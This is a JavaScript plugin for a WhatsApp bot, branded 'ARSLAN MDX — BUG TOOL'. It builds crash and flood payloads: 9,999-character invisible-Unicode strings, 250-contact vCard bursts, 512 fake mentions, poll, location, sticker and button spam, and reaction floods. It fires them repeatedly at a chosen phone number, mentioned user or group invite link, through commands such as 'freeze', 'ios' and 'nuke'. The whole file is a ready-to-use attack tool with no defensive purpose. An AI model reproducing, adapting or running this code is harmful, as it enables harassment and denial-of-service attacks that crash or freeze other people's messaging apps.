import { delay } from "@whiskeysockets/baileys";
import logger from "../utils/logger.js";

// ── COOLDOWN MAP ──────────────────────────────────────────────────────────────
const cooldowns = new Map();
const COOLDOWN_MS = 3000;

function checkCooldown(userId) {
  const now = Date.now();
  if (cooldowns.has(userId)) {
    const diff = now - cooldowns.get(userId);
    if (diff < COOLDOWN_MS) return Math.ceil((COOLDOWN_MS - diff) / 1000);
  }
  cooldowns.set(userId, now);
  return 0;
}

// ── PAYLOADS ──────────────────────────────────────────────────────────────────

// 1. Unicode crash — 9999 invisible chars
const POOL = [
  "\u200B","\u200C","\u200D","\u2060","\uFEFF","\u00AD",
  "\u180E","\u034F","\u115F","\u1160","\u17B4","\u17B5",
  "\u3164","\u0000","\u200E","\u200F","\u202A","\u202C",
  "\u2028","\u2029","\u206A","\u206B","\u206C","\u206D",
];
const crashStr = (n = 9999) =>
  Array.from({ length: n }, (_, i) => POOL[i % POOL.length]).join("");

// 2. VCard flood — 250 contacts
const vcardBulk = (n = 250) =>
  Array.from({ length: n }, (_, i) => ({
    vcard: [
      "BEGIN:VCARD", "VERSION:3.0",
      `FN:ARSLAN_${String(i).padStart(4, "0")}`,
      "ORG:ArslaTechs Bug;",
      `TEL;type=CELL;waid=923${String(i).padStart(9,"0")}:+923${String(i).padStart(9,"0")}`,
      `EMAIL:bug${i}@arslanmd.com`,
      "END:VCARD",
    ].join("\n"),
    displayName: `ARSLAN_${String(i).padStart(4,"0")}`,
  }));

// 3. Fake mention jids — 512
const fakeJids = (n = 512) =>
  Array.from({ length: n }, (_, i) =>
    `923${String(i).padStart(9,"0")}@s.whatsapp.net`
  );

// 4. Poll — 20 options
const pollPayload = () => ({
  poll: {
    name: "⚡ ARSLAN MDX — ArslaTechs",
    values: Array.from({ length: 20 }, (_, i) => `BUG_${String(i).padStart(2,"0")}`),
    selectableCount: 20,
  },
});

// 5. Location spam — random Lahore coords
const locPayload = () => ({
  location: {
    degreesLatitude:  31.5204 + Math.random() * 0.05,
    degreesLongitude: 74.3587 + Math.random() * 0.05,
    name: "ARSLAN MDX Bug — ArslaTechs",
    address: "Lahore, Pakistan",
  },
});

// 6. Blank sticker
const blankWebp = Buffer.from(
  "UklGRlYAAABXRUJQVlA4IEoAAADQAQCdASoBAAEAAUAmJZQCdAEO/gHOAAD++P///////////////////////wA=",
  "base64"
);

// 7. Button crash — unsupported buttons
const buttonCrash = () => ({
  viewOnceMessage: {
    message: {
      buttonsMessage: {
        contentText: "⚡ ARSLAN MDX",
        footerText:  "ArslaTechs",
        buttons: Array.from({ length: 20 }, (_, i) => ({
          buttonId:   `btn_${i}`,
          buttonText: { displayText: `BUG_${i}` },
          type: 1,
        })),
        headerType: 1,
      },
    },
  },
});

// 8. Reaction flood — invalid emoji reactions
const REACTIONS = ["💀","☠️","🤯","💥","⚡","🔥","❌","⛔","🚫","💣"];
const reactionFlood = async (sock, jid, msgKey, n = 20) => {
  for (let i = 0; i < n; i++) {
    await sock.sendMessage(jid, {
      react: {
        text: REACTIONS[i % REACTIONS.length],
        key:  msgKey,
      },
    });
    await delay(100);
  }
};

// ── SEND HELPERS ──────────────────────────────────────────────────────────────
const sendCrash   = async (sock, jid, n) => {
  for (let i = 0; i < n; i++) {
    await sock.sendMessage(jid, { text: crashStr() });
    await delay(250);
  }
};
const sendVcard   = async (sock, jid, n) => {
  for (let i = 0; i < n; i++) {
    await sock.sendMessage(jid, {
      contacts: { displayName: "⚡ ARSLAN MDX", contacts: vcardBulk(250) },
    });
    await delay(400);
  }
};
const sendMention = async (sock, jid, n) => {
  for (let i = 0; i < n; i++) {
    const jids = fakeJids(512);
    await sock.sendMessage(jid, {
      text: jids.map(j => "@" + j.split("@")[0]).join(" "),
      mentions: jids,
    });
    await delay(400);
  }
};
const sendPoll    = async (sock, jid, n) => {
  for (let i = 0; i < n; i++) {
    await sock.sendMessage(jid, pollPayload());
    await delay(300);
  }
};
const sendLoc     = async (sock, jid, n) => {
  for (let i = 0; i < n; i++) {
    await sock.sendMessage(jid, locPayload());
    await delay(200);
  }
};
const sendSticker = async (sock, jid, n) => {
  for (let i = 0; i < n; i++) {
    await sock.sendMessage(jid, {
      sticker: blankWebp,
      mimetype: "image/webp",
      isAnimated: false,
    });
    await delay(300);
  }
};
const sendButton  = async (sock, jid, n) => {
  for (let i = 0; i < n; i++) {
    await sock.sendMessage(jid, { ...buttonCrash() });
    await delay(300);
  }
};

// ── UI BUILDER ────────────────────────────────────────────────────────────────
const bugUI = (method, target, rounds, extra = "") =>
  `> ⚡ *ARSLAN MDX — BUG TOOL*
> ────────────────────────
> 📌 *Method:* ${method}
> 🎯 *Target:* ${target}
> 🔁 *Rounds:* ${rounds}${extra ? `\n> ${extra}` : ""}
> ────────────────────────
> 💫 _POWERED BY ARSLAN MD_ 💫`;

const doneUI = (method, target) =>
  `> ✅ *Attack Complete!*
> ────────────────────────
> 📌 *Method:* ${method}
> 🎯 *Target:* ${target}
> ────────────────────────
> 💫 _POWERED BY ARSLAN MD_ 💫`;

const errorUI = (msg) =>
  `> ❌ *Error*
> ────────────────────────
> ${msg}
> 💫 _POWERED BY ARSLAN MD_ 💫`;

const helpUI = (prefix) =>
  `> ⚡ *ARSLAN MDX — BUG MENU*
> ════════════════════════
> 🔸 \`${prefix}bug crash\` — Unicode crash flood
> 🔸 \`${prefix}bug vcard\` — 250 contacts flood
> 🔸 \`${prefix}bug mention\` — 512 fake mentions
> 🔸 \`${prefix}bug poll\` — 20-option poll flood
> 🔸 \`${prefix}bug loc\` — Location spam
> 🔸 \`${prefix}bug sticker\` — Sticker spam
> 🔸 \`${prefix}bug button\` — Button crash
> 🔸 \`${prefix}bug react\` — Reaction flood
> 🔸 \`${prefix}bug freeze\` — Android freeze
> 🔸 \`${prefix}bug ios\` — iOS crash
> 🔸 \`${prefix}bug nuke\` — 💥 FULL NUKE (all)
> 🔸 \`${prefix}bug group\` — Group crash
> ════════════════════════
> 📌 *Usage:*
> \`${prefix}bug <method> @mention [n]\`
> \`${prefix}bug <method> 923xxxxxxxx [n]\`
> \`${prefix}bug group https://chat.whatsapp.com/xxx [n]\`
> ────────────────────────
> 💫 _POWERED BY ARSLAN MD_ 💫`;

// ── RESOLVE TARGET ────────────────────────────────────────────────────────────
function resolveTarget(ctx) {
  // 1. @mention
  const mentioned = ctx.msg?.message?.extendedTextMessage?.contextInfo?.mentionedJid;
  if (mentioned?.length) return mentioned[0];

  // 2. quoted sender
  const quoted = ctx.msg?.message?.extendedTextMessage?.contextInfo?.participant;
  if (quoted) return quoted;

  // 3. raw number in args
  const raw = ctx.args?.[1];
  if (raw && /^\d{7,15}$/.test(raw)) return raw + "@s.whatsapp.net";

  return null;
}

// ── PLUGIN EXPORT ─────────────────────────────────────────────────────────────
export const pluginName = {
  name: "bug",
  aliases: ["bugger", "wa-bug", "wabug"],

  async run(ctx) {
    const { sock, msg, prefix, sender } = ctx;
    const jid    = msg.key.remoteJid;
    const sub    = (ctx.args?.[0] || "help").toLowerCase();

    // cooldown check
    const wait = checkCooldown(sender);
    if (wait) {
      return ctx.reply(
        `> ⏳ *Cooldown Active*\n> ${wait}s baad try karo.\n> 💫 _POWERED BY ARSLAN MD_ 💫`
      );
    }

    // help
    if (sub === "help" || !sub) {
      return ctx.reply(helpUI(prefix));
    }

    // ── group crash — special case ──────────────────────────────────────────
    if (sub === "group") {
      const link = ctx.args?.[1];
      const n    = Math.min(parseInt(ctx.args?.[2]) || 3, 10);
      if (!link || !link.includes("chat.whatsapp.com/")) {
        return ctx.reply(errorUI(`Group link do:\n> \`${prefix}bug group https://chat.whatsapp.com/xxx [n]\``));
      }
      try {
        await ctx.react("⏳");
        const code = link.split("chat.whatsapp.com/")[1].trim();
        const info = await sock.groupGetInviteInfo(code);
        const gJid = info.id;
        logger.bug(`group crash → ${gJid} x${n}`);
        await ctx.reply(bugUI("Group Crash", info.subject, n));
        for (let i = 0; i < n; i++) {
          await sendCrash(sock, gJid, 3);
          await sendVcard(sock, gJid, 1);
          await sendMention(sock, gJid, 2);
          await sendPoll(sock, gJid, 2);
          await delay(500);
        }
        await ctx.react("✅");
        await ctx.reply(doneUI("Group Crash", info.subject));
      } catch (err) {
        logger.err("group crash:", err.message);
        await ctx.react("❌");
        await ctx.reply(errorUI(err.message));
      }
      return;
    }

    // ── all other commands need a target ────────────────────────────────────
    const target = resolveTarget(ctx);
    if (!target) {
      return ctx.reply(
        `> ❌ *Target nahi mila!*\n> ────────────────────────\n> @mention karo, reply karo, ya number do:\n> \`${prefix}bug ${sub} 923xxxxxxxx [n]\`\n> 💫 _POWERED BY ARSLAN MD_ 💫`
      );
    }

    const n = Math.min(parseInt(ctx.args?.[2]) || getDefault(sub), 50);

    try {
      await ctx.react("⏳");
      logger.bug(`${sub} → ${target} x${n}`);

      switch (sub) {

        case "crash":
          await ctx.reply(bugUI("Unicode Crash Text", target, n, "9999 invisible chars per round"));
          await sendCrash(sock, target, n);
          break;

        case "vcard":
          await ctx.reply(bugUI("VCard Flood", target, n, "250 contacts per round"));
          await sendVcard(sock, target, n);
          break;

        case "mention":
          await ctx.reply(bugUI("Mention Flood", target, n, "512 fake jids per round"));
          await sendMention(sock, target, n);
          break;

        case "poll":
          await ctx.reply(bugUI("Poll Flood", target, n, "20 options per poll"));
          await sendPoll(sock, target, n);
          break;

        case "loc":
          await ctx.reply(bugUI("Location Spam", target, n, "Random Lahore coords"));
          await sendLoc(sock, target, n);
          break;

        case "sticker":
          await ctx.reply(bugUI("Sticker Spam", target, n, "Blank WebP sticker"));
          await sendSticker(sock, target, n);
          break;

        case "button":
          await ctx.reply(bugUI("Button Crash", target, n, "20 unsupported buttons"));
          await sendButton(sock, target, n);
          break;

        case "react":
          await ctx.reply(bugUI("Reaction Flood", target, n, "10 emoji reactions rapid fire"));
          await reactionFlood(sock, jid, msg.key, n);
          break;

        case "freeze":
          await ctx.reply(bugUI("Android Freeze", target, n, "Crash + Location combo"));
          await sendCrash(sock, target, n);
          await sendLoc(sock, target, 5);
          break;

        case "ios":
          await ctx.reply(bugUI("iOS Crash", target, n, "Mention + Crash combo"));
          await sendMention(sock, target, n);
          await sendCrash(sock, target, 5);
          break;

        case "nuke": {
          const rounds = Math.min(parseInt(ctx.args?.[2]) || 3, 10);
          await ctx.reply(bugUI("💥 FULL NUKE", target, rounds, "ALL methods active"));
          for (let i = 0; i < rounds; i++) {
            logger.bug(`nuke round ${i + 1}/${rounds}`);
            await sendCrash(sock, target, 5);
            await sendVcard(sock, target, 1);
            await sendMention(sock, target, 2);
            await sendPoll(sock, target, 2);
            await sendLoc(sock, target, 3);
            await sendSticker(sock, target, 2);
            await sendButton(sock, target, 2);
            await reactionFlood(sock, jid, msg.key, 10);
            await delay(600);
          }
          break;
        }

        default:
          return ctx.reply(helpUI(prefix));
      }

      await ctx.react("✅");
      await ctx.reply(doneUI(sub.toUpperCase(), target));
      logger.ok(`${sub} done → ${target}`);

    } catch (err) {
      logger.err(`bug ${sub}:`, err.message);
      await ctx.react("❌");
      await ctx.reply(errorUI(err.message));
    }
  },
};

// ── DEFAULT REPEAT VALUES ─────────────────────────────────────────────────────
function getDefault(sub) {
  const map = {
    crash:   10,
    vcard:   3,
    mention: 5,
    poll:    5,
    loc:     10,
    sticker: 10,
    button:  5,
    react:   20,
    freeze:  15,
    ios:     8,
    nuke:    3,
  };
  return map[sub] || 5;
}